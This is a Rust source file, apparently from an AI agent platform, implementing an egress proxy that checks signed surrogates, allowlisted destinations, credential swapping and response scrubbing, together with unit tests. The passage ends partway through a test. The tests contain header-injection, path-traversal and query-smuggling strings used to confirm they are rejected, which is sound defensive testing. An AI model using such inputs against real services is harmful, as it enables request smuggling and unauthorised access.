//! The egress proxy: validated, allowlisted outbound requests.
//!
//! The proxy is the only component that touches the network on the
//! agent's behalf. Every request goes through the same pipeline:
//!
//! 1. **Surrogate validation.** The HMAC signature, expiry, peer-uid
//!    binding, and destination binding are all checked. A surrogate
//!    minted for a different peer or destination is rejected.
//! 2. **Allowlist check.** The destination must be on the operator's
//!    allowlist (exact match). Unknown destinations are refused before
//!    any connection is attempted.
//! 3. **Credential swap.** The real credential is fetched from the
//!    vault and placed in the `Authorization` header. The agent's
//!    surrogate never leaves the proxy; the real credential never
//!    leaves the proxy's memory (zeroized after use). A **public
//!    source** is the exception: it is only read (`GET`, no
//!    body), and the credential lookup is never consulted for it. So is
//!    a **keyless local endpoint**, which the operator marked
//!    as taking no credential. A credential that is empty is no
//!    credential: the destination is denied, never sent a bare
//!    `Bearer`.
//! 4. **Bounded forwarding.** The request is forwarded; the response
//!    is capped at [`MAX_RESPONSE_BYTES`], or a streamed model reply
//!    at [`MAX_STREAM_RESPONSE_BYTES`] from a local server and
//!    [`MAX_HOSTED_STREAM_RESPONSE_BYTES`] over HTTPS. An upstream that returns
//!    more is cut off — the proxy never OOMs on a malicious upstream.
//!    A **local model endpoint** is forwarded in plain HTTP to
//!    its pinned loopback addresses only, each connection's peer
//!    verified first ([`crate::local`]); every other destination over
//!    HTTPS.
//! 5. **Scrub and refusal.** Each echo of the credential in the answer,
//!    in its headers and body, is masked ([`crate::scrub`]). An echo the
//!    agent would put back together, which no run of bytes holds to mask,
//!    refuses the answer ([`crate::scrub::echoed_in_reply`]).
//!
//! Every step is fail-closed. Failures are opaque to the agent.

use std::sync::Arc;

use zeroize::Zeroizing;

use crate::allowlist::Allowlist;
use crate::https::TlsClient;
use crate::surrogate::{SurrogateKey, ValidatedSurrogate, validate_surrogate};
use crate::{Error, Result};

/// Maximum upstream response body in bytes. Responses larger than this
/// are rejected — the proxy never buffers an unbounded upstream.
pub const MAX_RESPONSE_BYTES: usize = 1024 * 1024; // 1 MiB

/// Maximum body of a streamed model reply, in bytes: an answer to a
/// `POST` whose `content-type` is `text/event-stream` (WO-064). Every
/// other answer keeps [`MAX_RESPONSE_BYTES`].
///
/// A stream repeats its envelope in every event: measured at about 200
/// bytes a token on gemma4:12b, against 2 to 4 for the same reply sent
/// whole. This is the most a call bounded by `max_tokens` may write,
/// 16,384 tokens, at that rate, twice over: 6.25 MiB. The agent asks for a
/// stream only on a bounded call.
pub const MAX_STREAM_RESPONSE_BYTES: usize = 16_384 * 200 * 2;

/// Maximum body of a streamed reply over HTTPS, a hosted model's, in
/// bytes: an answer to a `POST` whose `content-type` is
/// `text/event-stream` (WO-064 slice 3).
///
/// A hosted call carries no `max_tokens` (#875 bounds a local server's
/// only), so this stands for a count of tokens instead: 131,072 at 128
/// bytes a token, above the 55 to 101 measured on one through
/// `OpenRouter`. 16 MiB. A longer reply is cut off, as one past
/// [`MAX_RESPONSE_BYTES`] is.
pub const MAX_HOSTED_STREAM_RESPONSE_BYTES: usize = 131_072 * 128;

/// Maximum request body in bytes. The agent cannot use the proxy to
/// exfiltrate unbounded data upstream.
pub const MAX_REQUEST_BYTES: usize = 1024 * 1024; // 1 MiB

/// The header `OpenRouter` names a call in, whose id [`Proxy::generation`]
/// asks by.
pub const GENERATION_ID: &str = "x-generation-id";

/// `OpenRouter`'s API, the one destination [`Proxy::generation`] and
/// [`Proxy::offers`] ask.
pub const OPENROUTER: &str = "openrouter.ai:443";

/// The longest [`Proxy::generation`] may take, or [`Proxy::offers`].
const GENERATION_TIME: std::time::Duration = std::time::Duration::from_secs(10);

/// The longest model's id [`Proxy::offers`] asks about, in bytes.
const MAX_MODEL_ID: usize = 128;

/// The longest id [`Proxy::generation`] asks about, in bytes.
const MAX_GENERATION_ID: usize = 128;

/// An outbound HTTP request, as the agent describes it.
///
/// The agent names the method, destination, path, headers, and body.
/// It does NOT name credentials — those come from the surrogate swap.
#[derive(Debug, Clone)]
pub struct EgressRequest {
    /// HTTP method: `GET`, `POST`, `PUT`, `DELETE`, etc.
    pub method: String,
    /// Destination `host:port`, must match the surrogate's binding and
    /// the allowlist.
    pub destination: String,
    /// Request path, starting with `/`. No scheme, host, or userinfo.
    pub path: String,
    /// Request headers (name, value). `Authorization` is forbidden here
    /// — it comes from the credential swap.
    pub headers: Vec<(String, String)>,
    /// Request body bytes. Bounded by [`MAX_REQUEST_BYTES`].
    pub body: Vec<u8>,
    /// The surrogate authorizing this request.
    pub surrogate_b64: String,
}

/// An outbound HTTP response, as returned to the agent.
///
/// Carries the status, headers, and bounded body. Never carries
/// credentials — the swap is one-way.
#[derive(Debug, Clone)]
pub struct EgressResponse {
    /// HTTP status code.
    pub status: u16,
    /// Response headers.
    pub headers: Vec<(String, String)>,
    /// Response body, capped at [`MAX_RESPONSE_BYTES`], or a streamed
    /// model reply at [`MAX_STREAM_RESPONSE_BYTES`] from a local server
    /// and [`MAX_HOSTED_STREAM_RESPONSE_BYTES`] over HTTPS.
    pub body: Vec<u8>,
}

/// The egress proxy.
///
/// Holds the surrogate HMAC key, the destination allowlist, and a
/// credential fetcher (the vault, via the broker). The HMAC key is
/// generated fresh for each proxy, so surrogates do not outlive it; the
/// allowlist can be shared, resolved once, by many proxies (see
/// [`Proxy::shared`]).
pub struct Proxy<F> {
    surrogate_key: SurrogateKey,
    allowlist: Arc<Allowlist>,
    /// Fetches the real credential for a destination. The closure
    /// receives the destination (`host:port`) and returns the
    /// credential bytes, or `None` if no credential is configured.
    /// The returned bytes are zeroized after the request completes.
    credential_fetcher: F,
    /// The HTTPS client and its one root store.
    tls: TlsClient,
    /// How long a forward waits for a local model's server that takes no
    /// connection yet (#539).
    starting: std::time::Duration,
}

impl<F> Proxy<F>
where
    F: Fn(&str) -> Option<Zeroizing<Vec<u8>>>,
{
    /// Constructs the proxy.
    ///
    /// Generates a fresh surrogate HMAC key. Parses the allowlist
    /// (fail-closed on invalid entries). HTTPS trusts the bundled roots
    /// only; [`Proxy::with_tls`] adds the operator's.
    ///
    /// # Errors
    ///
    /// Returns [`Error::InvalidAllowlist`] if the allowlist is
    /// malformed, or [`Error::Random`] if the OS will not provide
    /// randomness for the surrogate key.
    pub fn new(allowlist_raw: &str, credential_fetcher: F) -> Result<Self> {
        let allowlist = Arc::new(Allowlist::parse(allowlist_raw)?);
        Self::shared(allowlist, TlsClient::bundled()?, credential_fetcher)
    }

    /// A proxy over an allowlist already parsed and resolved, which other
    /// proxies may share, with `tls` as its HTTPS client.
    ///
    /// Only the surrogate HMAC key is new. A broker resolves its
    /// allowlist once and gives each session a proxy of its own over it,
    /// so no session resolves a destination again: what its DNS says
    /// later doesn't change the addresses its traffic goes to.
    ///
    /// # Errors
    ///
    /// Returns [`Error::Random`] if the OS will not provide randomness
    /// for the surrogate key.
    pub fn shared(
        allowlist: Arc<Allowlist>,
        tls: TlsClient,
        credential_fetcher: F,
    ) -> Result<Self> {
        Ok(Self {
            surrogate_key: SurrogateKey::generate()?,
            allowlist,
            credential_fetcher,
            tls,
            starting: crate::local::STARTING,
        })
    }

    /// The allowlist this proxy checks destinations against.
    #[must_use]
    pub fn allowlist(&self) -> &Allowlist {
        &self.allowlist
    }

    /// The proxy, with `tls` as its HTTPS client: the operator's root
    /// store.
    #[must_use]
    pub fn with_tls(self, tls: TlsClient) -> Self {
        Self { tls, ..self }
    }

    /// The proxy, waiting up to `starting` for a local model's server that
    /// takes no connection yet, in place of [`crate::local::STARTING`].
    ///
    /// For tests, the broker's too, of a call that fails as nothing answers
    /// it. Hatchling itself never sets it.
    #[must_use]
    pub fn with_starting(self, starting: std::time::Duration) -> Self {
        Self { starting, ..self }
    }

    /// Mints a surrogate for the given peer uid and destination.
    ///
    /// The destination must be on the allowlist — the broker checks the
    /// peer's grant first, then the proxy checks the allowlist here.
    /// Defense in depth: a grant for a non-allowlisted destination
    /// cannot produce a usable surrogate.
    ///
    /// # Errors
    ///
    /// Returns [`Error::DestinationDenied`] if the destination is not
    /// on the allowlist, or [`Error::InvalidSurrogate`] if the
    /// destination is malformed.
    pub fn mint_surrogate(
        &self,
        peer_uid: u32,
        destination: &str,
        ttl_secs: u64,
    ) -> Result<String> {
        if !self.allowlist.allows(destination) {
            return Err(Error::DestinationDenied);
        }
        crate::surrogate::mint_surrogate(&self.surrogate_key, peer_uid, destination, ttl_secs)
    }

    /// Forwards an egress request through the full validation pipeline.
    ///
    /// Validates the surrogate (signature, expiry, peer binding,
    /// destination binding), checks the allowlist, swaps in the real
    /// credential, forwards the request, and returns the bounded
    /// response.
    ///
    /// # Errors
    ///
    /// Returns [`Error::InvalidSurrogate`], [`Error::ExpiredSurrogate`],
    /// [`Error::PeerMismatch`], [`Error::DestinationMismatch`], or
    /// [`Error::DestinationDenied`] for validation failures;
    /// [`Error::UpstreamFailed`] or [`Error::ResponseTooLarge`] for
    /// forwarding failures, in an [`Error::Unfinished`] when the upstream
    /// named the call first. All are opaque to the agent.
    pub fn forward(&self, peer_uid: u32, request: &EgressRequest) -> Result<EgressResponse> {
        self.forward_or_cut(peer_uid, request, &crate::Cut::default())
    }

    /// As [`Proxy::forward`], with the upstream connection held for `cut`:
    /// cut from another thread, the connection is shut down and the
    /// forward fails at once, so an answer nobody will read isn't waited
    /// for, or made (#657).
    ///
    /// # Errors
    ///
    /// As [`Proxy::forward`]; [`Error::UpstreamFailed`] once cut.
    pub fn forward_or_cut(
        &self,
        peer_uid: u32,
        request: &EgressRequest,
        cut: &crate::Cut,
    ) -> Result<EgressResponse> {
        self.forward_watched(peer_uid, request, cut, &|_| {})
    }

    /// As [`Proxy::forward_or_cut`], with a streamed model reply's count of
    /// events said to `progress` as it's read: a number, at most twice a
    /// second and once at the end, never a byte of the reply, which is
    /// scrubbed whole before it's handed back, as any other is (WO-064).
    ///
    /// A `POST` sent whole is said as 0 first, before a byte of its answer
    /// is read: one that fails after it may still be billed (WO-066).
    ///
    /// # Errors
    ///
    /// As [`Proxy::forward_or_cut`].
    pub fn forward_watched(
        &self,
        peer_uid: u32,
        request: &EgressRequest,
        cut: &crate::Cut,
        progress: &dyn Fn(u64),
    ) -> Result<EgressResponse> {
        // 1. Surrogate validation: signature, expiry, format.
        let validated: ValidatedSurrogate =
            validate_surrogate(&self.surrogate_key, &request.surrogate_b64)?;

        // 2. Peer binding: the surrogate must have been minted for the
        // peer presenting it. A stolen surrogate from a different uid is
        // rejected here, even if the HMAC is valid.
        if validated.peer_uid != peer_uid {
            tracing::warn!(
                presenting_uid = peer_uid,
                surrogate_uid = validated.peer_uid,
                "egress surrogate peer mismatch"
            );
            return Err(Error::PeerMismatch);
        }

        // 3. Destination binding: the surrogate must have been minted
        // for the requested destination. Replay against a different
        // destination is rejected.
        if validated.destination != request.destination {
            tracing::warn!(
                requested = %request.destination,
                surrogate_dest = %validated.destination,
                "egress surrogate destination mismatch"
            );
            return Err(Error::DestinationMismatch);
        }

        // 4. Allowlist: the destination must be operator-approved. This
        // is checked at mint time too; re-checking here covers the case
        // where the allowlist changed between mint and use.
        if !self.allowlist.allows(&request.destination) {
            tracing::warn!(
                destination = %request.destination,
                "egress destination not on allowlist"
            );
            return Err(Error::DestinationDenied);
        }

        // 5. Request validation: method, path, headers, body bounds.
        validate_request(request)?;

        // 6. The model request policy: a model API is not asked to fetch
        // anything on the cell's behalf, and a model server on this machine
        // is asked for nothing but a model's answer.
        let local = self.allowlist.local(&request.destination);
        let (method, path, body) = (&request.method, &request.path, &request.body);
        if local.is_some() {
            crate::policy::check_local(method, path, body)
        } else {
            crate::policy::check(&request.destination, method, path, body)
        }
        .map_err(|reason| {
            tracing::warn!(
                destination = %request.destination,
                reason,
                "egress request refused by the model request policy"
            );
            Error::PolicyRefused { reason }
        })?;

        // 7. Credential swap: fetch the real credential for this
        // destination. The credential is zeroized after the request.
        let credential = self.credential_for(request)?;

        // 8. Forward the request, with the real credential if it has one:
        // a local model endpoint over its verified loopback connection,
        // anything else over HTTPS.
        let credential = credential.as_deref().map(Vec::as_slice);
        let mut response = if let Some(local) = local {
            crate::local::forward(
                local.addrs(),
                request,
                credential,
                cut,
                progress,
                self.starting,
            )?
        } else {
            let pinned = self
                .allowlist
                .addrs_for(&request.destination)
                .ok_or(Error::DestinationDenied)?;
            crate::https::forward(&self.tls, pinned, request, credential, cut, progress)?
        };

        // 9. Scrub: an upstream that echoes the credential must not hand
        // it to the cell.
        if credential.is_some_and(|credential| scrub_response(&mut response, credential)) {
            tracing::warn!(
                destination = %request.destination,
                "the upstream echoed the credential; it was scrubbed from the response"
            );
        }
        // 10. An echo the agent would put back together: split across a
        // stream's events, which no event holds whole, or written in JSON
        // escapes. The reply is read as the agent reads it, by its body
        // whatever its headers say, and refused, since no byte of it can
        // be masked to stop it.
        if credential
            .is_some_and(|credential| crate::scrub::echoed_in_reply(&response.body, credential))
        {
            tracing::warn!(
                destination = %request.destination,
                "the upstream echoed the credential in a form the agent would decode; the reply was refused"
            );
            return Err(Error::UpstreamFailed);
        }

        tracing::info!(
            peer_uid = peer_uid,
            destination = %request.destination,
            method = %request.method,
            status = response.status,
            "egress request forwarded"
        );
        Ok(response)
    }

    /// Asks `OpenRouter` about the call it made as `id` (#1054): what it
    /// cost, which a reply that ended early doesn't say.
    ///
    /// The one request made of the broker's own accord with a
    /// destination's credential. All of it but `id` is fixed, and `id` is
    /// held to the letters of one, so it can ask nothing else. No cell can
    /// make it, and its answer is for the broker's count alone, never a
    /// cell.
    ///
    /// # Errors
    ///
    /// [`Error::PolicyRefused`] when `id` isn't one of `OpenRouter`'s;
    /// [`Error::DestinationDenied`] when `OpenRouter` isn't on the
    /// allowlist as a destination with a credential, or has none;
    /// [`Error::UpstreamFailed`] or [`Error::ResponseTooLarge`] when the
    /// answer doesn't come, in time or at all.
    pub fn generation(&self, id: &str) -> Result<EgressResponse> {
        self.generation_at(OPENROUTER, id, GENERATION_TIME)
    }

    /// [`Proxy::generation`], of the server at `destination`, taking at
    /// most `time`.
    fn generation_at(
        &self,
        destination: &str,
        id: &str,
        time: std::time::Duration,
    ) -> Result<EgressResponse> {
        if !is_generation_id(id) {
            return Err(Error::PolicyRefused {
                reason: "a call's cost is asked by its id",
            });
        }
        let path = format!("/api/v1/generation?id={id}");
        self.asked(destination, path, true, time)
    }

    /// Asks `OpenRouter` who offers `model`, and at what price (#1054).
    ///
    /// What it answers anyone, so it's asked with no credential. All of it
    /// but `model` is fixed, and `model` is held to the letters of one.
    /// Its answer is for the broker's count alone, never a cell.
    ///
    /// # Errors
    ///
    /// [`Error::PolicyRefused`] when `model` isn't written as one of
    /// `OpenRouter`'s; [`Error::DestinationDenied`] when `OpenRouter` isn't
    /// on the allowlist; [`Error::UpstreamFailed`] or
    /// [`Error::ResponseTooLarge`] when the answer doesn't come, in time or
    /// at all.
    pub fn offers(&self, model: &str) -> Result<EgressResponse> {
        self.offers_at(OPENROUTER, model, GENERATION_TIME)
    }

    /// [`Proxy::offers`], of the server at `destination`, taking at most
    /// `time`.
    fn offers_at(
        &self,
        destination: &str,
        model: &str,
        time: std::time::Duration,
    ) -> Result<EgressResponse> {
        if !is_model_id(model) {
            return Err(Error::PolicyRefused {
                reason: "a model's price is asked by its id",
            });
        }
        let path = format!("/api/v1/models/{model}/endpoints");
        self.asked(destination, path, false, time)
    }

    /// What the server at `destination` answers a `GET` of `path`, with its
    /// credential when `keyed`, in at most `time`.
    fn asked(
        &self,
        destination: &str,
        path: String,
        keyed: bool,
        time: std::time::Duration,
    ) -> Result<EgressResponse> {
        if self.allowlist.local(destination).is_some() {
            return Err(Error::DestinationDenied);
        }
        let pinned = self
            .allowlist
            .addrs_for(destination)
            .ok_or(Error::DestinationDenied)?;
        let request = EgressRequest {
            method: String::from("GET"),
            destination: destination.to_owned(),
            path,
            headers: vec![(String::from("Accept"), String::from("application/json"))],
            body: Vec::new(),
            surrogate_b64: String::new(),
        };
        let credential = if keyed {
            // A public source has no credential to ask with.
            let credential = self.credential_for(&request)?;
            Some(credential.ok_or(Error::DestinationDenied)?)
        } else {
            None
        };
        let cut = crate::Cut::default();
        let (done, ended) = std::sync::mpsc::channel::<()>();
        std::thread::scope(|scope| {
            let late = cut.clone();
            scope.spawn(move || {
                if ended.recv_timeout(time) == Err(std::sync::mpsc::RecvTimeoutError::Timeout) {
                    late.cut();
                }
            });
            let answer = crate::https::forward(
                &self.tls,
                pinned,
                &request,
                credential.as_ref().map(|credential| credential.as_slice()),
                &cut,
                &|_| {},
            );
            drop(done);
            answer
        })
    }

    /// The credential the request goes out with.
    ///
    /// A public source is only read, and a keyless local endpoint was
    /// marked by the operator as taking none: neither consults the
    /// lookup. Every other destination must have a credential, and an
    /// empty one counts as none.
    fn credential_for(&self, request: &EgressRequest) -> Result<Option<Zeroizing<Vec<u8>>>> {
        if self.allowlist.is_public(&request.destination) {
            check_read_only(request)?;
            return Ok(None);
        }
        if self
            .allowlist
            .local(&request.destination)
            .is_some_and(crate::allowlist::Local::keyless)
        {
            return Ok(None);
        }
        match (self.credential_fetcher)(&request.destination) {
            Some(credential) if !credential.is_empty() => Ok(Some(credential)),
            Some(_) | None => {
                tracing::warn!(
                    destination = %request.destination,
                    "no credential configured for egress destination"
                );
                Err(Error::DestinationDenied)
            }
        }
    }
}

/// Whether `id` is written as `OpenRouter` writes a call's: `gen-`, then
/// letters, digits and hyphens.
pub(crate) fn is_generation_id(id: &str) -> bool {
    id.len() <= MAX_GENERATION_ID
        && id.strip_prefix("gen-").is_some_and(|rest| {
            !rest.is_empty()
                && rest
                    .bytes()
                    .all(|byte| byte.is_ascii_alphanumeric() || byte == b'-')
        })
}

/// Whether `model` is written as `OpenRouter` writes a model's id: who
/// made it, a slash and its name, each of letters, digits, hyphens,
/// underscores and dots, and starting with none of the dots.
fn is_model_id(model: &str) -> bool {
    let part = |part: &str| {
        !part.is_empty()
            && !part.starts_with('.')
            && part
                .bytes()
                .all(|byte| byte.is_ascii_alphanumeric() || b"-_.".contains(&byte))
    };
    model.len() <= MAX_MODEL_ID
        && model
            .split_once('/')
            .is_some_and(|(maker, name)| part(maker) && part(name))
}

/// A public source is read, never written: `GET`, with no body.
/// Anything else is denied, before any connection.
fn check_read_only(request: &EgressRequest) -> Result<()> {
    if request.method == "GET" && request.body.is_empty() {
        Ok(())
    } else {
        tracing::warn!(
            destination = %request.destination,
            method = %request.method,
            "egress write to a public source denied"
        );
        Err(Error::DestinationDenied)
    }
}

/// Overwrites the credential wherever it appears in a response: its
/// header names and values, and its body. Whether it was there.
fn scrub_response(response: &mut EgressResponse, credential: &[u8]) -> bool {
    let mut found = crate::scrub::scrub(&mut response.body, credential);
    for (name, value) in &mut response.headers {
        found |= crate::scrub::scrub_text(name, credential);
        found |= crate::scrub::scrub_text(value, credential);
    }
    found
}

/// The headers the agent may set (WO-066). Any other is refused, so a
/// header a vendor adds later is refused until it's read: a credential
/// (the swap writes the key), a cookie, one that picks the account's
/// project or organisation (and so whose spend limit applies), or one that
/// turns on a beta feature. `accept-encoding` and `te` are let through
/// here to be dropped when the request is framed, as before.
const AGENT_HEADERS: [&str; 7] = [
    "content-type",
    "accept",
    "accept-encoding",
    "te",
    "anthropic-version",
    "http-referer",
    "x-openrouter-title",
];

/// The one Anthropic API version a request may name (WO-066), kept in the
/// contract crate so the agent's Messages provider sends the one this
/// checks for.
pub use hatchling_core::messages_stream::ANTHROPIC_VERSION;

/// Whether `path` is a Messages endpoint's, which must name
/// [`ANTHROPIC_VERSION`].
fn is_messages(path: &str) -> bool {
    let path = crate::policy::endpoint_path(path);
    path.ends_with("/messages") || path.ends_with("/messages/count_tokens")
}

/// Validates the agent-supplied request fields.
///
/// The method must be a known HTTP method. The path must start with `/`
/// and contain no scheme, host, or userinfo. Only [`AGENT_HEADERS`] may be
/// set, the credential coming from the swap; an `anthropic-version` must be
/// [`ANTHROPIC_VERSION`], and a call to a Messages endpoint must name it.
/// The body must be within bounds.
fn validate_request(request: &EgressRequest) -> Result<()> {
    // Method: allowlist of safe methods.
    if !matches!(
        request.method.as_str(),
        "GET" | "POST" | "PUT" | "DELETE" | "PATCH" | "HEAD" | "OPTIONS"
    ) {
        return Err(Error::InvalidSurrogate); // Opaque: don't leak why.
    }

    // Path: must start with '/', no scheme/host/userinfo.
    if !request.path.starts_with('/') {
        return Err(Error::InvalidSurrogate);
    }
    if request.path.contains(['?', '#']) {
        // Query strings and fragments are not supported in v0.1.
        // (They'd need careful encoding to avoid injection.)
        return Err(Error::InvalidSurrogate);
    }
    if request.path.contains("//") {
        // No path traversal via double slashes.
        return Err(Error::InvalidSurrogate);
    }
    // No percent-encoding and no `.` or `..` segment: the request policy
    // reads the path a server routes on, not one it decodes into another
    // (#681). No API path Hatchling forwards needs them.
    if request.path.contains('%')
        || request
            .path
            .split('/')
            .any(|segment| segment == "." || segment == "..")
    {
        return Err(Error::InvalidSurrogate);
    }

    // Headers: only those the agent's provider sends. A credential comes
    // from the swap alone, and the host from the destination. The API
    // version the request policy was read against is the only one named.
    let mut versioned = false;
    for (name, value) in &request.headers {
        let lower = name.to_ascii_lowercase();
        if !AGENT_HEADERS.contains(&lower.as_str()) {
            return Err(Error::InvalidSurrogate);
        }
        if lower == "anthropic-version" {
            if value != ANTHROPIC_VERSION {
                return Err(Error::InvalidSurrogate);
            }
            versioned = true;
        }
    }
    if is_messages(&request.path) && !versioned {
        return Err(Error::InvalidSurrogate);
    }

    // Body bound.
    if request.body.len() > MAX_REQUEST_BYTES {
        return Err(Error::InvalidSurrogate);
    }

    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;

    fn test_proxy() -> Proxy<impl Fn(&str) -> Option<Zeroizing<Vec<u8>>>> {
        Proxy::new("internal:localhost:443", |_dest| {
            Some(Zeroizing::new(b"test-credential".to_vec()))
        })
        .unwrap()
    }

    /// The proxy takes the operator's root store whole.
    #[test]
    fn a_proxy_takes_its_tls_client_from_the_broker() {
        let bundled = test_proxy();
        assert_eq!(bundled.tls.operator_roots(), 0);
        let ca = crate::https::tests::pki("localhost").ca_pem;
        let tls = TlsClient::with_operator_bundle(ca.as_bytes()).unwrap();
        let proxy = test_proxy().with_tls(tls);
        assert_eq!(
            proxy.tls.operator_roots(),
            1,
            "the operator's client is the one used"
        );
        assert!(proxy.mint_surrogate(1000, "localhost:443", 3600).is_ok());
        let shown = format!("{:?}", proxy.tls);
        assert!(shown.contains("bundled_roots"), "{shown}");
    }

    /// A proxy says how far a streamed model reply has got over HTTPS, as
    /// it does over local HTTP (WO-064).
    #[test]
    fn a_proxy_says_how_far_an_https_stream_has_got() {
        use crate::https::tests::{Ending, pki, serve};
        let pki = pki("localhost");
        let events = b"data: {\"n\":1}\n\ndata: {\"n\":2}\n\ndata: {\"n\":3}\n\ndata: [DONE]\n\n";
        let mut answer = format!(
            "HTTP/1.1 200 OK\r\nContent-Type: text/event-stream\r\nContent-Length: {}\r\n\r\n",
            events.len()
        )
        .into_bytes();
        answer.extend_from_slice(events);
        let (addr, _) = serve(&pki, answer, Ending::Notify);
        let destination = format!("localhost:{}", addr.port());
        let tls = TlsClient::with_operator_bundle(pki.ca_pem.as_bytes()).unwrap();
        let proxy = Proxy::new(&format!("internal:{destination}"), |_: &str| {
            Some(Zeroizing::new(b"cred-zq-7".to_vec()))
        })
        .unwrap()
        .with_tls(tls);
        let request = EgressRequest {
            method: String::from("POST"),
            destination: destination.clone(),
            path: String::from("/v1/chat/completions"),
            headers: Vec::new(),
            body: b"{}".to_vec(),
            surrogate_b64: proxy.mint_surrogate(1000, &destination, 60).unwrap(),
        };
        let heard = std::cell::Cell::new(0);
        let reply = proxy
            .forward_watched(1000, &request, &crate::Cut::default(), &|count| {
                heard.set(count);
            })
            .unwrap();
        assert_eq!(reply.body, events);
        assert_eq!(heard.get(), 3);
    }

    /// What a call cost is asked by its id, with the destination's
    /// credential, and nothing else is: an id that could ask more, a
    /// destination that isn't `OpenRouter`'s as the operator allows it, or
    /// one with no credential is refused before any connection (#1054).
    #[test]
    fn a_calls_cost_is_asked_by_its_id_alone() {
        use crate::https::tests::{Ending, pki, serve};
        let pki = pki("localhost");
        let answer = b"HTTP/1.1 200 OK\r\nContent-Length: 11\r\n\r\n{\"data\":{}}".to_vec();
        let (addr, seen) = serve(&pki, answer, Ending::Notify);
        let destination = format!("localhost:{}", addr.port());
        let proxy = |entry: &str, credential: &'static [u8]| {
            Proxy::new(&format!("{entry}{destination}"), move |_: &str| {
                Some(Zeroizing::new(credential.to_vec()))
            })
            .unwrap()
            .with_tls(TlsClient::with_operator_bundle(pki.ca_pem.as_bytes()).unwrap())
        };
        let time = std::time::Duration::from_secs(10);
        let allowed = proxy("internal:", b"cred-zq-7");
        let longest = format!("gen-{}", "a".repeat(124));
        for id in [
            "",
            "gen-",
            "abc",
            "gen-a&id=b",
            "gen-a/../key",
            "gen-a b",
            "gen-a\r\nX: y",
            "gen-\u{e9}",
            &format!("{longest}a"),
        ] {
            assert!(
                matches!(
                    allowed.generation_at(&destination, id, time),
                    Err(Error::PolicyRefused { .. })
                ),
                "{id:?}"
            );
        }
        // Not OpenRouter's, unless the operator allows it.
        assert!(matches!(
            allowed.generation("gen-1"),
            Err(Error::DestinationDenied)
        ));
        let keyless = proxy("internal:", b"");
        let local = proxy("local:", b"cred-zq-7");
        for refused in [&keyless, &local] {
            assert!(matches!(
                refused.generation_at(&destination, "gen-1", time),
                Err(Error::DestinationDenied)
            ));
        }
        let told = allowed.generation_at(&destination, &longest, time).unwrap();
        assert_eq!(
            (told.status, told.body.as_slice()),
            (200, &b"{\"data\":{}}"[..])
        );
        let seen = seen.recv().unwrap();
        assert!(
            seen.starts_with(&format!("GET /api/v1/generation?id={longest} HTTP/1.1\r\n")),
            "{seen}"
        );
        assert!(
            seen.contains("\r\nAuthorization: Bearer cred-zq-7\r\n"),
            "{seen}"
        );
    }

    /// Who offers a model is asked by its id, with no credential, and
    /// nothing else is (#1054).
    #[test]
    fn who_offers_a_model_is_asked_by_its_id_alone() {
        use crate::https::tests::{Ending, pki, serve};
        let pki = pki("localhost");
        let answer = b"HTTP/1.1 200 OK\r\nContent-Length: 11\r\n\r\n{\"data\":{}}".to_vec();
        let (addr, seen) = serve(&pki, answer, Ending::Notify);
        let destination = format!("localhost:{}", addr.port());
        let proxy = |entry: &str| {
            Proxy::new(&format!("{entry}{destination}"), |_: &str| {
                unreachable!("it takes no credential")
            })
            .unwrap()
            .with_tls(TlsClient::with_operator_bundle(pki.ca_pem.as_bytes()).unwrap())
        };
        let time = std::time::Duration::from_secs(10);
        let allowed = proxy("internal:");
        let longest = format!("qwen/Qwen_3.5-{}", "a".repeat(114));
        for model in [
            "",
            "qwen",
            "qwen/",
            "/qwen",
            "qwen/a/b",
            "qwen/..",
            "../key",
            "qwen/a?x=b",
            "qwen/a#b",
            "qwen/a%2fb",
            "qwen/a b",
            "qwen/a:free",
            "~qwen/a",
            "qwen/a\r\nX: y",
            "qwen/\u{e9}",
            &format!("{longest}a"),
        ] {
            assert!(
                matches!(
                    allowed.offers_at(&destination, model, time),
                    Err(Error::PolicyRefused { .. })
                ),
                "{model:?}"
            );
        }
        // Not OpenRouter's, unless the operator allows it; nor a server on
        // this machine.
        for refused in [
            allowed.offers("qwen/a"),
            proxy("local:").offers_at(&destination, "qwen/a", time),
        ] {
            assert!(matches!(refused, Err(Error::DestinationDenied)));
        }
        let told = allowed.offers_at(&destination, &longest, time).unwrap();
        assert_eq!(
            (told.status, told.body.as_slice()),
            (200, &b"{\"data\":{}}"[..])
        );
        let seen = seen.recv().unwrap();
        let asked = format!("GET /api/v1/models/{longest}/endpoints HTTP/1.1\r\n");
        assert!(seen.starts_with(&asked), "{seen}");
        assert!(!seen.to_lowercase().contains("authorization"), "{seen}");
    }

    /// A server that doesn't answer what a call cost, or who offers a
    /// model, is let go of in time (#1054).
    #[test]
    fn a_cost_that_isnt_answered_is_let_go() {
        let silent = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
        let destination = format!("localhost:{}", silent.local_addr().unwrap().port());
        let proxy = Proxy::new(&format!("internal:{destination}"), |_: &str| {
            Some(Zeroizing::new(b"cred-zq-7".to_vec()))
        })
        .unwrap();
        let began = std::time::Instant::now();
        let time = std::time::Duration::from_millis(200);
        assert!(matches!(
            proxy.generation_at(&destination, "gen-1", time),
            Err(Error::UpstreamFailed)
        ));
        assert!(matches!(
            proxy.offers_at(&destination, "qwen/a", time),
            Err(Error::UpstreamFailed)
        ));
        let took = began.elapsed();
        assert!(took >= time * 2 && took.as_secs() < 20, "{took:?}");
    }

    /// A reply that echoes the credential in a form the agent would put
    /// back together (split across a stream's events, whatever the reply
    /// is labelled, or in JSON escapes) is refused; one that echoes it
    /// within an event is masked, as any answer is (WO-064 slice 3).
    #[test]
    fn a_credential_the_agent_would_put_back_together_never_reaches_the_cell() {
        use crate::https::tests::{Ending, pki, serve};
        let pki = pki("localhost");
        let answer = |kind: &str, events: &[u8]| {
            let mut answer = format!(
                "HTTP/1.1 200 OK\r\nContent-Type: {kind}\r\nContent-Length: {}\r\n\r\n",
                events.len()
            )
            .into_bytes();
            answer.extend_from_slice(events);
            answer
        };
        let split = b"data: {\"choices\":[{\"delta\":{\"content\":\"cred-z\"}}]}\n\ndata: {\"choices\":[{\"delta\":{\"content\":\"q-7\"}}]}\n\ndata: [DONE]\n\n";
        let whole =
            b"data: {\"choices\":[{\"delta\":{\"content\":\"cred-zq-7\"}}]}\n\ndata: [DONE]\n\n";
        let tls = TlsClient::with_operator_bundle(pki.ca_pem.as_bytes()).unwrap();
        let forward = |kind: &str, events: &[u8]| {
            let (addr, _) = serve(&pki, answer(kind, events), Ending::Notify);
            let destination = format!("localhost:{}", addr.port());
            let proxy = Proxy::new(&format!("internal:{destination}"), |_: &str| {
